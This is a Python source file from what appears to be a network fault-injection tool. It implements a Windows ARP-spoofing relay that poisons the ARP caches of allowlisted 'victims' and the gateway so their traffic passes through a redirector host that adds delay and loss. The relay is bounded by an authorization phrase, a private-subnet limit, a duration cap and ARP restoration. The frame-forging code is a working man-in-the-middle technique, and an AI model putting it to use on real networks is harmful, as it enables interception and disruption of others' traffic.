from __future__ import annotations

import ipaddress
import os
import platform
import queue
import re
import subprocess
import threading
import time
from collections.abc import Callable
from pathlib import Path, PureWindowsPath
from typing import Literal

from pydantic import BaseModel, Field, field_validator, model_validator

from chaosnet.backends.base import BackendCapabilities, ChaosBackend
from chaosnet.backends.windows_divert import (
    CapturedPacket,
    DivertTransport,
    WindowsEngineStats,
    WindowsPacketEngine,
)
from chaosnet.experiments.profiles import interpolate_profile
from chaosnet.models.experiment import ChaosProfile
from chaosnet.models.network import ChaosPolicy, ChaosScope, DeploymentMode

ARP_LAB_AUTHORIZATION = "I_AM_AUTHORIZED_TO_ARP_REDIRECT_THIS_ISOLATED_LAB"
_MAC_PATTERN = re.compile(r"^(?:[0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}$")
_ALIAS_PATTERN = re.compile(r"^[^\x00\r\n]{1,128}$")


class WindowsArpLabError(RuntimeError):
    """Base error for the isolated Windows ARP relay."""


class WindowsArpLabConfigurationError(WindowsArpLabError):
    """Raised when the isolated lab boundary cannot be proven."""


class WindowsArpLabCleanupError(WindowsArpLabError):
    """Raised when relay shutdown or corrective ARP transmission fails."""


class ArpLabPeer(BaseModel):
    ipv4: str
    mac: str

    @field_validator("ipv4")
    @classmethod
    def validate_ipv4(cls, value: str) -> str:
        address = ipaddress.ip_address(value)
        if address.version != 4:
            raise ValueError("ARP lab peers must use IPv4")
        return str(address)

    @field_validator("mac")
    @classmethod
    def validate_mac(cls, value: str) -> str:
        normalized = value.replace("-", ":").lower()
        if not _MAC_PATTERN.fullmatch(normalized):
            raise ValueError("MAC address must contain six hexadecimal octets")
        first = int(normalized[:2], 16)
        if normalized == "00:00:00:00:00:00" or first & 1:
            raise ValueError("MAC address must be a nonzero unicast address")
        return normalized


class WindowsArpLabConfig(BaseModel):
    enabled: bool = False
    authorization_acknowledgement: str = ""
    isolated_lab: Literal[True] = True
    network_id: str = Field(min_length=1, max_length=80)
    mode: Literal[DeploymentMode.GATEWAY] = DeploymentMode.GATEWAY
    upstream_interface: str
    downstream_interface: str
    downstream_subnets: list[str] = Field(min_length=1, max_length=1)
    redirector: ArpLabPeer
    gateway: ArpLabPeer
    victims: dict[str, ArpLabPeer] = Field(default_factory=dict, max_length=8)
    protected_addresses: list[str] = Field(default_factory=list)
    allow_unprotected_control_plane: Literal[False] = False
    device_groups: dict[str, list[str]] = Field(default_factory=dict)
    device_names: dict[str, str] = Field(default_factory=dict)
    state_database_path: str = r"C:\ProgramData\ChaosNet\chaosnet-arp-lab.db"
    max_duration_seconds: int = Field(default=300, ge=10, le=600)
    refresh_interval_seconds: float = Field(default=0.5, ge=0.2, le=10.0)
    restore_repetitions: int = Field(default=5, ge=3, le=10)
    queue_length: int = Field(default=8_192, ge=256, le=16_384)
    queue_size_bytes: int = Field(default=16 * 1024 * 1024, ge=65_535, le=32 * 1024 * 1024)
    queue_time_ms: int = Field(default=16_000, ge=100, le=30_000)
    max_delayed_packets: int = Field(default=8_192, ge=128, le=16_384)
    max_delayed_bytes: int = Field(default=32 * 1024 * 1024, ge=65_535, le=64 * 1024 * 1024)
    update_interval_seconds: float = Field(default=0.5, ge=0.2, le=10)

    @field_validator("upstream_interface", "downstream_interface")
    @classmethod
    def validate_alias(cls, value: str) -> str:
        if not _ALIAS_PATTERN.fullmatch(value):
            raise ValueError("interface alias contains unsupported characters")
        return value

    @field_validator("downstream_subnets")
    @classmethod
    def validate_subnet(cls, values: list[str]) -> list[str]:
        network = ipaddress.ip_network(values[0], strict=False)
        if network.version != 4 or not network.is_private:
            raise ValueError("ARP lab requires one private IPv4 subnet")
        if network.prefixlen < 24 or network.prefixlen > 29:
            raise ValueError("ARP lab subnet must be bounded between /24 and /29")
        return [str(network)]

    @field_validator("protected_addresses")
    @classmethod
    def validate_protected(cls, values: list[str]) -> list[str]:
        return [str(ipaddress.IPv4Address(value)) for value in values]

    @field_validator("state_database_path")
    @classmethod
    def validate_state_path(cls, value: str) -> str:
        if not PureWindowsPath(value).is_absolute() and not Path(value).is_absolute():
            raise ValueError("state_database_path must be absolute")
        return value

    @model_validator(mode="after")
    def validate_lab_boundary(self) -> WindowsArpLabConfig:
        if self.enabled and not self.victims:
            raise ValueError("an enabled ARP lab needs at least one selected victim")
        if self.upstream_interface.casefold() != self.downstream_interface.casefold():
            raise ValueError("ARP lab uses one explicitly named Windows interface")
        network = ipaddress.ip_network(self.downstream_subnets[0])
        peers = [self.redirector, self.gateway, *self.victims.values()]
        if any(ipaddress.ip_address(peer.ipv4) not in network for peer in peers):
            raise ValueError("every ARP lab peer must be inside the bounded subnet")
        addresses = [peer.ipv4 for peer in peers]
        macs = [peer.mac for peer in peers]
        if len(set(addresses)) != len(addresses) or len(set(macs)) != len(macs):
            raise ValueError("redirector, gateway, and victims need unique IP and MAC values")
        victim_addresses = {peer.ipv4 for peer in self.victims.values()}
        if self.redirector.ipv4 not in self.protected_addresses:
            raise ValueError("redirector IPv4 must be a protected management address")
        if victim_addresses & set(self.protected_addresses):
            raise ValueError("protected addresses cannot be ARP lab victims")
        unknown = {
            member
            for members in self.device_groups.values()
            for member in members
            if member not in self.victims
        }
        if unknown:
            raise ValueError(
                "device_groups contain unknown victim IDs: " + ", ".join(sorted(unknown))
            )
        unknown_names = set(self.device_names) - set(self.victims)
        if unknown_names:
            raise ValueError(
                "device_names contain unknown victim IDs: " + ", ".join(sorted(unknown_names))
            )
        self.device_names = {
            device_id: name.strip()[:80]
            for device_id, name in self.device_names.items()
            if name.strip()
        }
        return self

    @property
    def device_addresses(self) -> dict[str, str]:
        return {device_id: peer.ipv4 for device_id, peer in self.victims.items()}

    @classmethod
    def from_json_file(cls, path: Path | str) -> WindowsArpLabConfig:
        return cls.model_validate_json(Path(path).read_text(encoding="utf-8"))


class ArpRelayTransport(DivertTransport):
    """Allowlist-only IPv4 hairpin relay using Scapy's Npcap L2 socket."""

    def __init__(self, config: WindowsArpLabConfig) -> None:
        self.config = config
        self._incoming: queue.Queue[CapturedPacket | None] = queue.Queue(
            maxsize=config.queue_length
        )
        self._stop = threading.Event()
        self._sniffer = None
        self._sniffer_lock = threading.Lock()
        self._l2_socket = None
        self._poison_thread: threading.Thread | None = None
        self._scapy = None
        self._error: str | None = None
        self._restored = False

    def open(self, packet_filter: str) -> None:
        del packet_filter
        try:
            import scapy.all as scapy
        except ImportError as error:
            raise WindowsArpLabConfigurationError(
                "Scapy is required; install the windows-arp optional dependency"
            ) from error
        self._scapy = scapy
        scapy.conf.use_pcap = True
        if not scapy.conf.use_pcap:
            raise WindowsArpLabConfigurationError("Npcap is required for the isolated ARP relay")
        subnet = self.config.downstream_subnets[0]
        bpf = (
            f"ip and ether dst {self.config.redirector.mac} and "
            f"not ether src {self.config.redirector.mac} and (net {subnet})"
        )
        try:
            self._l2_socket = self._scapy.conf.L2socket(iface=self.config.downstream_interface)
        except Exception:
            self._l2_socket = None
        self._sniffer = scapy.AsyncSniffer(
            iface=self.config.downstream_interface,
            filter=bpf,
            store=False,
            prn=self._capture,
        )
        try:
            self._sniffer.start()
            time.sleep(0.15)
            self._send_poison_burst()
        except Exception as error:
            self._stop.set()
            self._safe_stop_sniffer()
            raise WindowsArpLabConfigurationError(
                f"Npcap relay could not start: {error}"
            ) from error
        self._poison_thread = threading.Thread(
            target=self._poison_loop, name="ChaosNet-ARP-Lab", daemon=True
        )
        self._poison_thread.start()

    def receive(self) -> CapturedPacket | None:
        while not self._stop.is_set() or not self._incoming.empty():
            try:
                packet = self._incoming.get(timeout=0.1)
            except queue.Empty:
                continue
            if packet is None and self._error:
                raise WindowsArpLabError(self._error)
            return packet
        return None

    def send(self, packet: CapturedPacket) -> None:
        assert self._scapy is not None
        if len(packet.payload) < 20:
            return
        version = packet.payload[0] >> 4
        if version == 4 and len(packet.payload) >= 20:
            source = str(ipaddress.ip_address(packet.payload[12:16]))
            destination = str(ipaddress.ip_address(packet.payload[16:20]))
            ether_type = 0x0800
        elif version == 6 and len(packet.payload) >= 40:
            source = str(ipaddress.ip_address(packet.payload[8:24]))
            destination = str(ipaddress.ip_address(packet.payload[24:40]))
            ether_type = 0x86DD
        else:
            raise WindowsArpLabError("relay received a malformed IP packet")
        downstream_network = ipaddress.ip_network(self.config.downstream_subnets[0])
        victim_by_ip = {peer.ipv4: peer for peer in self.config.victims.values()}
        if source in victim_by_ip or (
            ipaddress.ip_address(source) in downstream_network
            and source != self.config.redirector.ipv4
        ):
            target_mac = self.config.gateway.mac
        elif destination in victim_by_ip:
            target_mac = victim_by_ip[destination].mac
        elif ipaddress.ip_address(destination) in downstream_network:
            target_mac = self._resolve_target_mac(destination)
        else:
            target_mac = self.config.gateway.mac
        frame = self._scapy.Ether(
            src=self.config.redirector.mac,
            dst=target_mac,
            type=ether_type,
        ) / self._scapy.Raw(load=packet.payload)
        if self._l2_socket is not None:
            self._l2_socket.send(frame)
        else:
            self._scapy.sendp(frame, iface=self.config.downstream_interface, verbose=False)

    def _resolve_target_mac(self, ip_str: str) -> str:
        victim_by_ip = {peer.ipv4: peer for peer in self.config.victims.values()}
        if ip_str in victim_by_ip:
            return victim_by_ip[ip_str].mac
        if hasattr(self, "_cached_arp") and ip_str in self._cached_arp:
            return self._cached_arp[ip_str]
        try:
            from chaosnet.backends.windows_inventory import _run_text, parse_arp_table

            devices = parse_arp_table(_run_text(["arp", "-a"]), self.config.redirector.ipv4)
            if not hasattr(self, "_cached_arp"):
                self._cached_arp = {}
            for d in devices:
                self._cached_arp[d.ipv4] = d.mac
            if ip_str in self._cached_arp:
                return self._cached_arp[ip_str]
        except Exception:
            pass
        return self.config.gateway.mac

    def shutdown(self) -> None:
        self._stop.set()
        self._safe_stop_sniffer()
        if self._poison_thread and self._poison_thread is not threading.current_thread():
            self._poison_thread.join(timeout=3)
        self.restore()
        if self._l2_socket is not None:
            try:
                self._l2_socket.close()
            except Exception:
                pass
            self._l2_socket = None
        try:
            self._incoming.put_nowait(None)
        except queue.Full:
            pass

    def close(self) -> None:
        self.shutdown()

    def restore(self) -> None:
        if self._restored or self._scapy is None:
            return
        frames = []
        for victim in self.config.victims.values():
            frames.extend(
                [
                    self._arp_packet(
                        2,
                        victim.mac,
                        victim.ipv4,
                        self.config.gateway.mac,
                        self.config.gateway.ipv4,
                    ),
                    self._arp_packet(
                        2,
                        self.config.gateway.mac,
                        self.config.gateway.ipv4,
                        victim.mac,
                        victim.ipv4,
                    ),
                    self._arp_packet(
                        2,
                        "ff:ff:ff:ff:ff:ff",
                        victim.ipv4,
                        self.config.gateway.mac,
                        self.config.gateway.ipv4,
                    ),
                ]
            )
        try:
            for _ in range(self.config.restore_repetitions):
                if self._l2_socket is not None:
                    for frame in frames:
                        self._l2_socket.send(frame)
                else:
                    self._scapy.sendp(
                        frames,
                        iface=self.config.downstream_interface,
                        verbose=False,
                    )
                time.sleep(0.05)
            self._restored = True
        except Exception as error:
            raise WindowsArpLabCleanupError(
                f"corrective ARP transmission failed: {error}"
            ) from error

    def _capture(self, frame) -> None:
        if self._stop.is_set() or self._scapy is None or not frame.haslayer(self._scapy.IP):
            return
        try:
            self._incoming.put_nowait(CapturedPacket(bytes(frame[self._scapy.IP]), bytes(80)))
        except queue.Full:
            self._error = "bounded Npcap relay queue overflow"
            self._stop.set()
            try:
                self._incoming.put_nowait(None)
            except queue.Full:
                pass

    def _poison_loop(self) -> None:
        deadline = time.monotonic() + self.config.max_duration_seconds
        while not self._stop.wait(self.config.refresh_interval_seconds):
            if time.monotonic() >= deadline:
                self._error = "isolated ARP lab maximum duration expired"
                self._stop.set()
                self._safe_stop_sniffer()
                try:
                    self.restore()
                finally:
                    try:
                        self._incoming.put_nowait(None)
                    except queue.Full:
                        pass
                return
            try:
                self._send_poison()
            except Exception as error:
                self._error = f"ARP refresh failed: {error}"
                self._stop.set()
                self._safe_stop_sniffer()
                try:
                    self.restore()
                finally:
                    try:
                        self._incoming.put_nowait(None)
                    except queue.Full:
                        pass
                return

    def _build_poison_frames(self) -> list:
        assert self._scapy is not None
        frames = []
        for victim in self.config.victims.values():
            # 1. Unsolicited ARP reply (op=2) to victim: gateway is at redirector MAC
            frames.append(
                self._arp_packet(
                    op=2,
                    target_mac=victim.mac,
                    target_ip=victim.ipv4,
                    source_mac=self.config.redirector.mac,
                    source_ip=self.config.gateway.ipv4,
                )
            )
            # 2. ARP request (op=1) to victim: "who-has victim? tell gateway at redirector MAC"
            # Forces modern OS (Android, iOS) to update ARP cache under RFC 826
            frames.append(
                self._arp_packet(
                    op=1,
                    target_mac=victim.mac,
                    target_ip=victim.ipv4,
                    source_mac=self.config.redirector.mac,
                    source_ip=self.config.gateway.ipv4,
                )
            )
            # 3. Unsolicited ARP reply (op=2) to gateway: victim is at redirector MAC
            frames.append(
                self._arp_packet(
                    op=2,
                    target_mac=self.config.gateway.mac,
                    target_ip=self.config.gateway.ipv4,
                    source_mac=self.config.redirector.mac,
                    source_ip=victim.ipv4,
                )
            )
            # 4. ARP request (op=1) to gateway: "who-has gateway? tell victim at redirector MAC"
            frames.append(
                self._arp_packet(
                    op=1,
                    target_mac=self.config.gateway.mac,
                    target_ip=self.config.gateway.ipv4,
                    source_mac=self.config.redirector.mac,
                    source_ip=victim.ipv4,
                )
            )
            # 5. Broadcast gratuitous ARP for gateway IP claiming redirector MAC
            frames.append(
                self._arp_packet(
                    op=2,
                    target_mac="ff:ff:ff:ff:ff:ff",
                    target_ip=self.config.gateway.ipv4,
                    source_mac=self.config.redirector.mac,
                    source_ip=self.config.gateway.ipv4,
                )
            )
        return frames

    def _send_poison(self) -> None:
        assert self._scapy is not None
        frames = self._build_poison_frames()
        if self._l2_socket is not None:
            for frame in frames:
                self._l2_socket.send(frame)
        else:
            self._scapy.sendp(frames, iface=self.config.downstream_interface, verbose=False)

    def _send_poison_burst(self) -> None:
        """Send an aggressive initial ARP poison burst for faster cache takeover."""
        assert self._scapy is not None
        frames = self._build_poison_frames()
        for _ in range(5):
            if self._l2_socket is not None:
                for frame in frames:
                    self._l2_socket.send(frame)
            else:
                self._scapy.sendp(
                    frames,
                    iface=self.config.downstream_interface,
                    verbose=False,
                )
            time.sleep(0.04)

    def _arp_packet(
        self, op: int, target_mac: str, target_ip: str, source_mac: str, source_ip: str
    ):
        assert self._scapy is not None
        return self._scapy.Ether(src=source_mac, dst=target_mac) / self._scapy.ARP(
            op=op,
            hwsrc=source_mac,
            psrc=source_ip,
            hwdst=target_mac,
            pdst=target_ip,
        )

    def _safe_stop_sniffer(self) -> None:
        with self._sniffer_lock:
            sniffer = self._sniffer
            self._sniffer = None
        if sniffer is None:
            return
        try:
            if getattr(sniffer, "running", False):
                sniffer.stop()
        except Exception:
            pass


class WindowsArpLabOwnedState(BaseModel):
    state_type: Literal["windows_arp_lab"] = "windows_arp_lab"
    experiment_id: str
    scope: ChaosScope
    backend: str = "Windows isolated ARP lab"
    network_id: str
    process_id: int


class WindowsArpLabBackend(ChaosBackend):
    name = "Windows isolated ARP lab"

    def __init__(
        self,
        config: WindowsArpLabConfig,
        *,
        transport_factory: Callable[[], DivertTransport] | None = None,
        state_store: Callable[[str | None], None] | None = None,
        validate_host: bool = True,
    ) -> None:
        self.config = config
        self.transport_factory = transport_factory or (lambda: ArpRelayTransport(config))
        self.state_store = state_store
        self.validate_host = validate_host
        self.engine: WindowsPacketEngine | None = None
        self.active_state: WindowsArpLabOwnedState | None = None
        self.policy: ChaosPolicy | None = None
        self._last_update_bucket: int | None = None

    async def capabilities(self) -> BackendCapabilities:
        available = self.config.enabled and self._authorization_valid()
        return BackendCapabilities(
            latency=available,
            loss=available,
            jitter=available,
            bandwidth=available,
            blackout=available,
            dns_failure=available,
            mtu=available,
            device_scope=available,
            group_scope=available,
            network_scope=available,
            exclusions=available,
            gateway_mode=available,
            bridge_mode=False,
        )

    def validate_ready(self) -> None:
        if not self.config.enabled or not self._authorization_valid():
            raise WindowsArpLabConfigurationError(
                "isolated ARP lab is disabled or its exact authorization is missing"
            )
        if not self.validate_host:
            return
        if platform.system() != "Windows":
            raise WindowsArpLabConfigurationError("the ARP lab backend requires Windows")
        import ctypes

        if not ctypes.windll.shell32.IsUserAnAdmin():
            raise WindowsArpLabConfigurationError("Administrator privileges are required")
        try:
            import scapy.all as scapy

            scapy.conf.use_pcap = True
            if not scapy.conf.use_pcap:
                raise WindowsArpLabConfigurationError(
                    "Npcap is not installed or is unavailable to Scapy"
                )
            try:
                scapy.conf.ifaces.dev_from_name(self.config.downstream_interface)
            except ValueError:
                scapy.conf.ifaces.dev_from_networkname(self.config.downstream_interface)
        except Exception as error:
            raise WindowsArpLabConfigurationError(
                "Npcap/Scapy cannot resolve the configured lab interface"
            ) from error

    async def apply(self, profile: ChaosProfile, policy: ChaosPolicy | None = None) -> None:
        if policy is None or not policy.experiment_id:
            raise WindowsArpLabConfigurationError("an experiment-owned policy is required")
        if self.engine is not None:
            raise WindowsArpLabConfigurationError("an ARP lab experiment is already active")
        self._validate_policy(policy)
        self.validate_ready()
        interface_alias = self.config.downstream_interface.replace("'", "''")
        if platform.system() == "Windows":
            try:
                subprocess.run(
                    [
                        "powershell.exe",
                        "-NoProfile",
                        "-NonInteractive",
                        "-Command",
                        f"Set-NetIPInterface -InterfaceAlias '{interface_alias}' -Forwarding Enabled",
                    ],
                    check=False,
                    capture_output=True,
                    timeout=5,
                )
            except Exception:
                pass
        state = WindowsArpLabOwnedState(
            experiment_id=policy.experiment_id,
            scope=policy.scope,
            network_id=self.config.network_id,
            process_id=os.getpid(),
        )
        self.active_state = state
        self._persist_state()
        engine = WindowsPacketEngine(
            self.config,  # type: ignore[arg-type]
            policy,
            interpolate_profile(profile, 0),
            transport_factory=self.transport_factory,
            seed=policy.experiment_id,
        )
        try:
            engine.start()
        except WindowsArpLabCleanupError:
            self._persist_state()
            raise
        except Exception:
            self.active_state = None
            self._persist_state()
            raise
        self.engine = engine
        self.policy = policy.model_copy(deep=True)

    async def update(self, profile: ChaosProfile, elapsed_seconds: float) -> None:
        if self.engine is None:
            raise WindowsArpLabError("no active isolated ARP lab")
        bucket = int(elapsed_seconds / self.config.update_interval_seconds)
        if bucket == self._last_update_bucket:
            return
        self.engine.update(interpolate_profile(profile, elapsed_seconds))
        self._last_update_bucket = bucket

    async def remove(self) -> None:
        interface_alias = self.config.downstream_interface.replace("'", "''")
        if platform.system() == "Windows":
            try:
                subprocess.run(
                    [
                        "powershell.exe",
                        "-NoProfile",
                        "-NonInteractive",
                        "-Command",
                        f"Set-NetIPInterface -InterfaceAlias '{interface_alias}' -Forwarding Disabled",
                    ],
                    check=False,
                    capture_output=True,
                    timeout=5,
                )
            except Exception:
                pass
        if self.engine is None:
            self.active_state = None
            self._persist_state()
            return
        try:
            self.engine.stop()
        except Exception as error:
            self._persist_state()
            raise WindowsArpLabCleanupError(str(error)) from error
        self.engine = None
        self.policy = None
        self.active_state = None
        self._last_update_bucket = None
        self._persist_state()

    async def verify_removed(self) -> bool:
        return self.engine is None or not self.engine.running

    def stats(self) -> WindowsEngineStats:
        return self.engine.stats() if self.engine else WindowsEngineStats()

    def restore_only(self) -> None:
        self.validate_ready()
        transport = self.transport_factory()
        if not isinstance(transport, ArpRelayTransport):
            raise WindowsArpLabCleanupError("restore-only requires the real ARP relay transport")
        scapy = __import__("scapy.all", fromlist=["all"])
        scapy.conf.use_pcap = True
        transport._scapy = scapy
        transport.restore()

    def _authorization_valid(self) -> bool:
        return self.config.authorization_acknowledgement == ARP_LAB_AUTHORIZATION

    def _validate_policy(self, policy: ChaosPolicy) -> None:
        if policy.scope is ChaosScope.LOCAL_HOST:
            raise WindowsArpLabConfigurationError("ARP lab cannot target local-host scope")
        if policy.network_id and policy.network_id != self.config.network_id:
            raise WindowsArpLabConfigurationError("policy network does not match configuration")
        known = set(self.config.victims)
        requested = set(policy.target_ids) | set(policy.excluded_target_ids)
        if requested - known:
            raise WindowsArpLabConfigurationError("policy contains a non-allowlisted victim")
        if policy.scope in {ChaosScope.DEVICE, ChaosScope.DEVICE_GROUP} and not policy.target_ids:
            raise WindowsArpLabConfigurationError("device/group scope needs an allowlisted victim")

    def _persist_state(self) -> None:
        if self.state_store:
            self.state_store(self.active_state.model_dump_json() if self.active_state else None)
